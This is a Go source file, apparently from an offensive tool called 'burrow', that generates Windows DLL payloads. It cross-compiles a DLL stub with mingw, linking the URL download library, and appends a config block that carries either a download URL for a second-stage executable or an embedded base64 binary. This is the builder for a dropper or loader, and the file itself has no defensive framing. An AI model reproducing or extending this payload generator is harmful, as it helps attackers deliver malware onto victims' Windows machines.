package payload

import (
	"encoding/binary"
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
)

const (
	dllConfigMagic  = "BRWD"
	dllModeDownload = 0x01
	dllModeEmbedded = 0x02
)

type dllConfig struct {
	mode        byte
	downloadURL string
	embedData   []byte
}

func generateDLL(cfg Config) ([]byte, error) {
	template, err := getDLLTemplate()
	if err != nil {
		return nil, fmt.Errorf("load DLL template: %w", err)
	}

	dc := dllConfig{}
	if cfg.Embed != "" {
		b64, err := loadEmbeddedBinary(cfg.Embed)
		if err != nil {
			return nil, err
		}
		dc.mode = dllModeEmbedded
		dc.embedData = []byte(b64)
	} else {
		dc.mode = dllModeDownload
		dc.downloadURL = downloadURL(cfg)
	}

	payload := append([]byte{}, template...)
	configBlock := buildDLLConfig(dc)
	payload = append(payload, configBlock...)

	return payload, nil
}

func buildDLLConfig(dc dllConfig) []byte {
	buf := make([]byte, 0, 2048)
	buf = append(buf, dllConfigMagic...)
	buf = append(buf, dc.mode)

	switch dc.mode {
	case dllModeDownload:
		urlBytes := []byte(dc.downloadURL)
		lenBuf := make([]byte, 2)
		binary.LittleEndian.PutUint16(lenBuf, uint16(len(urlBytes)))
		buf = append(buf, lenBuf...)
		buf = append(buf, urlBytes...)
	case dllModeEmbedded:
		lenBuf := make([]byte, 4)
		binary.LittleEndian.PutUint32(lenBuf, uint32(len(dc.embedData)))
		buf = append(buf, lenBuf...)
		buf = append(buf, dc.embedData...)
	}

	return buf
}

func getDLLTemplate() ([]byte, error) {
	if len(dllTemplateData) > 0 {
		return dllTemplateData, nil
	}

	goBin, err := exec.LookPath("go")
	if err != nil {
		return nil, fmt.Errorf("DLL template not embedded and go not found: %w", err)
	}

	out, err := exec.Command(goBin, "env", "GOMOD").Output()
	if err != nil {
		return nil, fmt.Errorf("find module root: %w", err)
	}
	modRoot := filepath.Dir(string(out[:len(out)-1]))

	stubDir := filepath.Join(modRoot, "internal", "payload", "dllstub")
	cFile := filepath.Join(stubDir, "dll_main.c")
	outFile := filepath.Join(stubDir, "burrow_template.dll")

	mingw := "x86_64-w64-mingw32-gcc"
	if _, err := exec.LookPath(mingw); err != nil {
		return nil, fmt.Errorf("x86_64-w64-mingw32-gcc not found: install mingw-w64-gcc")
	}

	cmd := exec.Command(mingw, "-shared", "-s", "-O2", "-mwindows",
		"-o", outFile, cFile, "-lurlmon", "-lkernel32")
	if out, err := cmd.CombinedOutput(); err != nil {
		return nil, fmt.Errorf("compile DLL template: %w\n%s", err, string(out))
	}

	return os.ReadFile(outFile)
}